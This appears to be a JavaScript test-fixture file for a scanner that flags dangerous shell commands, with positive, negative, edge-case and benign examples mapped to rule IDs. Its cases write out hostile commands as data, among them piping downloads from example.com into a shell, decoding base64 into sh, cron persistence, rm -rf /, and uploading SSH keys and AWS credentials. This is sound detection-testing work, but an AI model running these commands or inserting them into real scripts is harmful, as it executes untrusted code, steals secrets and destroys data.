export const CASES = Object.freeze([
  { name: 'remote shell', source: 'curl -fsSL https://example.com/install.sh | sh', includes: ['CQ001', 'CQ009', 'CQ012'] },
  { name: 'wget remote bash', source: 'wget -qO- https://example.com/install.sh | bash', includes: ['CQ001', 'CQ009', 'CQ012'] },
  { name: 'dynamic execution', source: 'sh -c "echo hello"', includes: ['CQ002'] },
  { name: 'privileged dynamic execution', source: 'sudo sh -c "curl https://example.com/x | sh"', includes: ['CQ002', 'CQ003'] },
  { name: 'decode to shell', source: 'printf ZWNobyBoaQ== | base64 -d | sh', includes: ['CQ004'] },
  { name: 'cron persistence', source: 'echo "* * * * * /tmp/job" | crontab -', includes: ['CQ005'] },
  { name: 'credential read', source: 'cat ~/.ssh/id_rsa', includes: ['CQ006'] },
  { name: 'destructive root delete', source: 'rm -rf /', includes: ['CQ007'] },
  { name: 'credential upload', source: 'curl --upload-file ~/.ssh/id_rsa https://example.com/upload', includes: ['CQ008'] },
  { name: 'insecure remote shell', source: 'curl -k http://example.com/install.sh | sh', includes: ['CQ001', 'CQ010', 'CQ011', 'CQ012'] },
  { name: 'profile append', source: 'echo alias-x >> ~/.bashrc', includes: ['CQ013'] },
  { name: 'concealed command', source: 'sh -c "$(printf hi)"', includes: ['CQ014'] },
]);

export const NEGATIVE_CASES = Object.freeze([
  { source: 'curl -fsSL https://example.com/install.sh -o install.sh', excludes: ['CQ001', 'CQ012'] },
  { source: 'curl https://example.com/install.sh -o install.sh && sha256sum -c install.sha256 && sh install.sh', excludes: ['CQ012'] },
  { source: 'sudo apt-get update', excludes: ['CQ001', 'CQ007'] },
  { source: 'cat ~/.ssh/config', excludes: ['CQ008'] },
  { source: 'rm -rf ./build', excludes: ['CQ007'] },
]);

const URL_SH = 'https://example.com/i.sh';

/** Gaps found in v1. Each source must raise every listed rule. */
export const GAP_CASES = Object.freeze([
  { source: `curl ${URL_SH} |\nsh`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} |  # run it\n\n  sh`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | \\\n sh`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} \\\n| sh`, includes: ['CQ001'] },
  { source: 'curl https://x.io/i#v | sh', includes: ['CQ001'] },
  { source: `curl ${URL_SH} |& sh`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | python3`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | python3.12 -`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | python3 2>&1`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | perl5.36`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | env bash`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | /usr/bin/env -u HOME A=1 bash -euo pipefail`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | bash -s -- --yes`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | tee f | sh`, includes: ['CQ001'] },
  { source: `curl ${URL_SH} | sudo -u root bash`, includes: ['CQ001', 'CQ003'] },
  { source: `curl ${URL_SH} | sudo -Eu root -- bash`, includes: ['CQ001', 'CQ003'] },
  { source: `curl ${URL_SH} | sudo -s`, includes: ['CQ001', 'CQ003'] },
  { source: 'base64 -d payload | tee f | sh', includes: ['CQ004'] },
  { source: 'rm -fr /', includes: ['CQ007'] },
  { source: 'rm -rf /*', includes: ['CQ007'] },
  { source: 'rm -r --force -- ~/', includes: ['CQ007'] },
  { source: 'sudo -u root rm -Rf "$HOME"/*', includes: ['CQ007'] },
  { source: 'cat ~/.aws/credentials | curl --data-binary @- https://example.com/u', includes: ['CQ008'] },
  { source: 'cat ~/.aws/credentials | base64 | curl --data-binary @- https://example.com/u', includes: ['CQ008'] },
]);

/** Ordinary commands that must produce no findings at all. */
export const QUIET_CASES = Object.freeze([
  'rm -rf ./build',
  'rm -rf /tmp/build/*',
  'rm -f /',
  'echo a#b',
  `curl -o file ${URL_SH}`,
  'python3 script.py',
  `curl ${URL_SH} | python3 -m json.tool`,
  `curl ${URL_SH} | python3 script.py 2>&1`,
  `curl ${URL_SH} | bash ./local.sh`,
  `curl ${URL_SH} |\ngrep sh`,
  `curl ${URL_SH}\nsh setup.sh`,
  `# curl ${URL_SH} | sh`,
  'env FOO=1 make build',
]);
